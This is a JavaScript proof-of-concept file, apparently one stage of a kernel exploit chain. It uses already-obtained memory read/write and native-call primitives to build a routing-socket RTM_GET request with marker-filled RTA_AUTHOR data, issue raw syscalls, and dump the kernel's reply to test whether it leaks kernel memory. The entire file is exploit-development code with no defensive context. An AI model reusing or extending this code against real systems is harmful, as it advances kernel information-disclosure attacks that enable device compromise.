// Diagnostic: verify the exact RTM_GET request/reply layout and whether the
// RTA_AUTHOR bytes are echoed from the user message or come from kernel memory.
// The whole request is pre-filled, the author record is filled with unique
// 0xdead........ markers, and both the request and the reply are dumped.
function poc_run() {
  const base = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const msg = malloc(0x400);
  const reply = malloc(0x1000);
  const opt = malloc(16);
  const ts = malloc(0x10);

  for (let i = 0; i < 0x400; i++) write8(msg + i, 0xaa);
  for (let i = 0; i < 0x98; i++) write8(msg + i, 0);

  write32(opt, 5);
  write64(ts, 0);
  write64(ts + 8, 10000000);

  write16(msg + 0, 0x1f0);      // rtm_msglen
  write8(msg + 2, 5);           // RTM_VERSION
  write8(msg + 3, 4);           // RTM_GET
  write32(msg + 12, 0x41);      // RTA_DST | RTA_AUTHOR
  write32(msg + 20, 0x1234);    // rtm_seq

  write8(msg + 0x98, 0x58);     // DST sa_len
  write8(msg + 0x99, 2);        // AF_INET
  write32(msg + 0x9c, 0x0100007f);

  write8(msg + 0xf0, 0xff);     // AUTHOR sa_len
  write8(msg + 0xf1, 28);       // AF_INET6
  for (let k = 0; k < 14; k++) write64(msg + 0xf8 + k * 8, 0xdead00000000 + k);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'req_098', addr: msg + 0x98, length: 32 },
    { tag: 'req_0f0', addr: msg + 0xf0, length: 48 },
    { tag: 'req_1e0', addr: msg + 0x1e0, length: 16 },
    { tag: 'rep_098', addr: reply + 0x98, length: 48 },
    { tag: 'rep_0c8', addr: reply + 0xc8, length: 64 },
    { tag: 'rep_108', addr: reply + 0x108, length: 64 },
    { tag: 'rep_148', addr: reply + 0x148, length: 64 },
    { tag: 'rep_188', addr: reply + 0x188, length: 64 },
  ];

  return [
    { rax: SYSCALL.socket, address: native_context.targets.syscall_wrapper, args: [17, 3, 0], tag: 'rtm_socket' },
    { rax: SYSCALL.setsockopt, address: native_context.targets.syscall_wrapper, args: [5, 0xffff, 0x20, opt, 16], tag: 'rtm_sockopt' },
    { rax: SYSCALL.write, address: native_context.targets.syscall_wrapper, args: [5, msg, 0x1f0], tag: 'rtm_write' },
    { rax: SYSCALL.nanosleep, address: native_context.targets.syscall_wrapper, args: [ts, 0], tag: 'rtm_sleep' },
    { address: base + 0x1cd70, args: [5, reply, 0x1000, 0x80, 0, 0], tag: 'rtm_recv_full' },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
    { rax: SYSCALL.close, address: native_context.targets.syscall_wrapper, args: [5], tag: 'rtm_close' },
  ];
}
